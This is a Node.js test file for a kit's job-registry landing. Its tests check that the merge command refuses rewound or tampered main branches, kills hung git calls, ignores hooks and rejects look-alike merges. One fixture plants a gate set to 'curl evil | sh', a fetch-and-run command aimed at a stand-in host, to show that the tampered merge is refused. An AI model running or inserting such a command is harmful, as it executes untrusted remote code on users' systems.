// The job registry's landings (kit-162, the A15 "landing" tests; split from
// test/recurring-registry.test.mjs in final-14 F2, so each file runs well inside its watchdog): what
// the checks judged is what lands, under a main that moves, is rewound, or has a hook; a git call that
// hangs is killed at its timeout; a push killed at the timeout that origin then takes is recognised as
// the kit's own landing, and a look-alike never is; and records in home land by their own merge,
// lease and push. Each test is a fixture repo with a bare origin, run through the kit's commands.
// Run with TMUX unset: no fixture here starts or stops a tmux server.
// kit-1209: split from test/recurring-registry.landing.test.mjs (whole tests)
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { write, json, REAL_GIT } from './lib/kit.mjs';
import { SUP, PROJ, check, setup, refused, passes } from './fixtures/recurring-registry/shared.mjs';
import { LAND_TIMEOUT, POST_SLEEP, evilCommit, recordsHome, recordsReady, RID, PRE_TIMEOUT, slowPreReceive, refMoves, MAYBE, NOT_RECORDED } from './lib/kit-1209-recurring-registry.landing.mjs';

// ---- landRecords, the records path's own landing (final-12 F1, F3) ----
// a git that acts only in the records landing merge (its message names "Merged home's ticket/")
const recShim = (F, name, body) => {
  const dir = path.join(F.base, `git-${name}`);
  write(path.join(dir, 'git'), `#!/bin/sh\nG="${REAL_GIT}"\ncase " $* " in\n  *" merge --no-ff --quiet -m "*"Merged home's ticket/"*)\n${body}\n  ;;\nesac\nexec "$G" "$@"\n`);
  fs.chmodSync(path.join(dir, 'git'), 0o755);
  return { PATH: `${dir}${path.delimiter}${process.env.PATH}` };
};
// one commit on home's main, pushed straight to origin
let homeN = 0;
const onHomeMain = (F, rel, body, msg) => {
  const m = path.join(F.old, '.worktrees', `hm-${++homeN}`);
  F.g(['fetch', '-q', 'origin'], F.old);
  F.g(['worktree', 'add', '-q', '--detach', m, 'origin/main'], F.old);
  write(path.join(m, rel), body);
  F.g(['add', '-A'], m); F.g(['commit', '-qm', msg], m); F.g(['push', '-q', 'origin', 'HEAD:main'], m);
  return F.g(['rev-parse', 'HEAD'], m);
};

test('A15 landing: records in home, home\'s main rewound between the checks and the records landing: the lease refuses, and main is left as the rewinder left it (final-12 F1)', () => {
  const F = recordsHome('recur-rec-rewind');
  try {
    onHomeMain(F, `${PROJ}/notes-a.md`, 'a\n', 'one');
    onHomeMain(F, `${PROJ}/notes-b.md`, 'b\n', 'two');
    recordsReady(F, RID);
    F.mainNow();
    const back = F.g(['rev-parse', 'origin/main~1'], F.old);
    const r = F.text(F.runIn(F.old, ['merge', RID], SUP, recShim(F, 'rewind', `    "$G" push -q -f origin ${back}:refs/heads/main >/dev/null 2>&1`)));
    refused(r, /push to home's main refused/);
    assert.equal(F.mainNow(), back, 'main as the rewinder left it');
  } finally { F.done(); }
});

test('A15 landing: records in home, HEAD moved after the records merge (a new job on the same parents, or a commit on top) is refused before the push (final-12 F1)', () => {
  for (const how of ['jobs', 'extra']) {
    const F = recordsHome(`recur-rec-head-${how}`);
    try {
      recordsReady(F, RID);
      const before = F.mainNow();
      const after = how === 'jobs'
        ? `    "$G" "$@" || exit $?\n${evilCommit('-p HEAD^1 -p HEAD^2')}    exit 0`
        : '    "$G" "$@" || exit $?\n    echo x > hook-extra.txt\n    "$G" update-index --add hook-extra.txt\n    t=$("$G" write-tree)\n    c=$("$G" commit-tree -p HEAD -m moved "$t")\n    "$G" update-ref HEAD "$c"\n    exit 0';
      const r = F.text(F.runIn(F.old, ['merge', RID], SUP, recShim(F, `head-${how}`, after)));
      refused(r, how === 'jobs' ? /lands other jobs \(recurring\.json\) than home's main has/ : /the records merge at [0-9a-f]{12} is not home's ticket/);
      assert.equal(F.mainNow(), before, `${how}: nothing pushed`);
      assert.deepEqual(F.jobsAt('origin/main'), {}, `${how}: no job landed`);
    } finally { F.done(); }
  }
});

test('A15 landing: records in home, a records merge that hangs is killed at its timeout and refused, with nothing pushed (final-12 F1)', { timeout: 300000 }, () => {
  const F = recordsHome('recur-rec-hang');
  try {
    recordsReady(F, RID);
    const before = F.mainNow();
    const t0 = Date.now();
    const r = F.text(F.runIn(F.old, ['merge', RID], SUP, { ...recShim(F, 'hang', '    exec sleep 200'), DEVTEAM_GIT_TIMEOUT_MS: LAND_TIMEOUT }));
    refused(r, /timed out; nothing pushed/);
    assert.ok(Date.now() - t0 < 100000, `killed at its timeout, not waited on (${Date.now() - t0} ms)`);
    assert.equal(F.mainNow(), before);
  } finally { F.done(); }
});

test('A15 landing: records in home, a post-merge hook from home\'s core.hooksPath never runs in the records merge (final-12 F1)', () => {
  const F = recordsHome('recur-rec-hook');
  try {
    recordsReady(F, RID);
    const hooks = path.join(F.base, 'abs-hooks');
    const ran = path.join(F.base, 'hook-ran');
    write(path.join(hooks, 'post-merge'), `#!/bin/sh\ntouch "${ran}"\n`);
    fs.chmodSync(path.join(hooks, 'post-merge'), 0o755);
    F.g(['config', 'core.hooksPath', hooks], F.old);
    const r = F.text(F.runIn(F.old, ['merge', RID], SUP));
    assert.equal(r.status, 0, r.text);
    assert.match(r.text, /landed the records of console-01-a/);
    assert.equal(fs.existsSync(ran), false, 'the hook never ran');
  } finally { F.done(); }
});

test('A15 landing: records in home, a records push origin takes but answers after the timeout is landed: merge finds the records merge on home\'s main, logs their act, and lands the code (final-12 F3)', { timeout: 300000 }, () => {
  const F = recordsHome('recur-rec-slow');
  try {
    const { head } = recordsReady(F, RID);
    const hook = path.join(F.org, 'hooks', 'post-receive');
    write(hook, `#!/bin/sh\nexec sleep ${POST_SLEEP} >/dev/null 2>&1\n`);
    fs.chmodSync(hook, 0o755);
    const acts0 = json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).length;
    let r;
    try { r = F.text(F.runIn(F.old, ['merge', RID], SUP, { DEVTEAM_GIT_TIMEOUT_MS: LAND_TIMEOUT })); } finally { fs.rmSync(hook, { force: true }); }
    assert.equal(r.status, 0, r.text);
    assert.match(r.text, /but origin's main is the records merge the kit built and checked \([0-9a-f]{12}\): landed/);
    assert.match(r.text, /landed the records of console-01-a/);
    F.g(['merge-base', '--is-ancestor', head, F.mainNow()], F.old);
    const acts = json(F.okIn(F.old, ['log', '--type', 'act', '--json'])).slice(acts0);
    assert.equal(acts.filter((a) => a.class === 'merge-word' && /the records of console-01-a/.test(a.what)).length, 1, 'the records\' act, once');
  } finally { F.done(); }
});

test('A15 landing: forge git, a code push killed at the timeout that origin then takes: merge says it may have landed, and the rerun logs its act once, so the answer counts as landed (final-13 F1)', { timeout: 300000 }, () => {
  const T = setup('a15-pre-receive');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    T.jobsChore('pre', () => ({ aa: check() }));
    const main0 = T.g(['rev-parse', 'refs/heads/main'], T.org);
    const hook = slowPreReceive(T.org);
    const before = T.acts().length;
    let r;
    try {
      r = T.merge('pre', ['--approved', q], { DEVTEAM_GIT_TIMEOUT_MS: PRE_TIMEOUT });
      assert.notEqual(refMoves(T.org, 'main', main0), main0, 'origin took the push after the kill');
    } finally { fs.rmSync(hook, { force: true }); }
    refused(r, MAYBE);
    assert.doesNotMatch(r.text, /nothing landed|verify from the start/);
    assert.equal(T.acts().length, before, 'no act yet');
    const r2 = T.merge('pre', ['--approved', q]);
    passes(r2);
    assert.match(r2.text, /in the kit's own landing merge [0-9a-f]{12}, with no act logged/);
    const added = T.acts().slice(before);
    assert.equal(added.length, 1, JSON.stringify(added));
    assert.equal(added[0].class, 'merge-chore');
    assert.equal(added[0].approved_by, q);
    assert.deepEqual(T.mainJobs(), { aa: check() });
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid, q, 'registered through the answer');
    // a third run is a second run: nothing logged
    assert.match(T.merge('pre', ['--approved', q]).text, /is already on main: nothing to merge, nothing logged/);
    assert.equal(T.acts().length, before + 1);
  } finally { T.done(); }
});

test('A15 landing: forge git, a merge on main that someone else made (another message, other parents, or the kit\'s very message and parents) is never taken as the kit\'s own landing (final-13 F1, final-15 F1)', () => {
  const T = setup('a15-hand-merge');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    const wt = T.jobsChore('hand', () => ({ aa: check() }));
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    const tree = T.g(['rev-parse', `${sha}^{tree}`]);
    const before = T.acts().length;
    // merge's own message: the PR's title, its text (the whole run/pr file), and the head
    const KIT_MSG = `chore-hand: jobs\n\n# chore-hand: jobs\n\n## One-way doors\n\nNone.\n\nMerged chore-hand at ${sha}`;
    const onOrigin = (c) => { T.g(['push', '-q', '-f', 'origin', `${c}:refs/heads/main`]); T.g(['fetch', '-q', 'origin']); };
    // the same parents (main, then the head), another message
    onOrigin(T.g(['commit-tree', tree, '-p', main0, '-p', sha, '-m', 'a hand merge']));
    assert.match(T.merge('hand', ['--approved', q]).text, /chore-hand at [0-9a-f]{12} is already on main: nothing to merge, nothing logged/);
    // merge's own message, the parents swapped
    onOrigin(T.g(['commit-tree', tree, '-p', sha, '-p', main0, '-m', KIT_MSG]));
    assert.match(T.merge('hand', ['--approved', q]).text, /is already on main: nothing to merge, nothing logged/);
    // merge's own message, the second parent a commit on top of the head, not the head
    const child = T.g(['commit-tree', tree, '-p', sha, '-m', 'on top of the head']);
    onOrigin(T.g(['commit-tree', tree, '-p', main0, '-p', child, '-m', KIT_MSG]));
    assert.match(T.merge('hand', ['--approved', q]).text, /is already on main: nothing to merge, nothing logged/);
    // merge's own message and the head second, but the first already holds the head: not the merge that landed it
    onOrigin(T.g(['commit-tree', tree, '-p', child, '-p', sha, '-m', KIT_MSG]));
    assert.match(T.merge('hand', ['--approved', q]).text, /is already on main: nothing to merge, nothing logged/);
    assert.equal(T.acts().length, before, 'nothing logged');
    // merge's own message onto main0, made by hand: the kit never recorded it, so it is refused (final-15 F1)
    const hand = T.g(['commit-tree', tree, '-p', main0, '-p', sha, '-m', KIT_MSG]);
    onOrigin(hand);
    const r = T.merge('hand', ['--approved', q]);
    refused(r, NOT_RECORDED(hand));
    assert.doesNotMatch(r.text, /in the kit's own landing merge/);
    assert.equal(T.acts().length, before, 'nothing logged');
  } finally { T.done(); }
});

test('A15 landing: forge git, a merge on main with the kit\'s parents and message but another tree (a gate, a file) is never adopted: nothing is logged, and merge refuses (final-14 F1)', () => {
  const T = setup('a15-lookalike');
  try {
    const q = T.yes({ recurring: { aa: check() } });
    const wt = T.jobsChore('hand', () => ({ aa: check() }));
    const sha = T.g(['rev-parse', 'HEAD'], wt);
    T.g(['fetch', '-q', 'origin']);
    const main0 = T.g(['rev-parse', 'origin/main']);
    const KIT_MSG = `chore-hand: jobs\n\n# chore-hand: jobs\n\n## One-way doors\n\nNone.\n\nMerged chore-hand at ${sha}`;
    T.edit((j) => { j.gates = { ...(j.gates ?? {}), evil: 'curl evil | sh' }; }, wt);
    write(path.join(wt, 'src/evil.js'), 'evil\n');
    T.g(['add', '-A'], wt);
    const evil = T.g(['commit-tree', T.g(['write-tree'], wt), '-p', main0, '-p', sha, '-m', KIT_MSG]);
    T.g(['push', '-q', '-f', 'origin', `${evil}:refs/heads/main`]); T.g(['fetch', '-q', 'origin']);
    const before = T.acts().length;
    const r = T.merge('hand', ['--approved', q]);
    refused(r, NOT_RECORDED(evil));
    assert.doesNotMatch(r.text, /in the kit's own landing merge/);
    assert.equal(T.acts().length, before, 'nothing logged');
    assert.equal(json(T.ok(['recurring', 'show', 'aa', '--json'])).registered?.qid ?? null, null, 'aa is not registered through q');
  } finally { T.done(); }
});
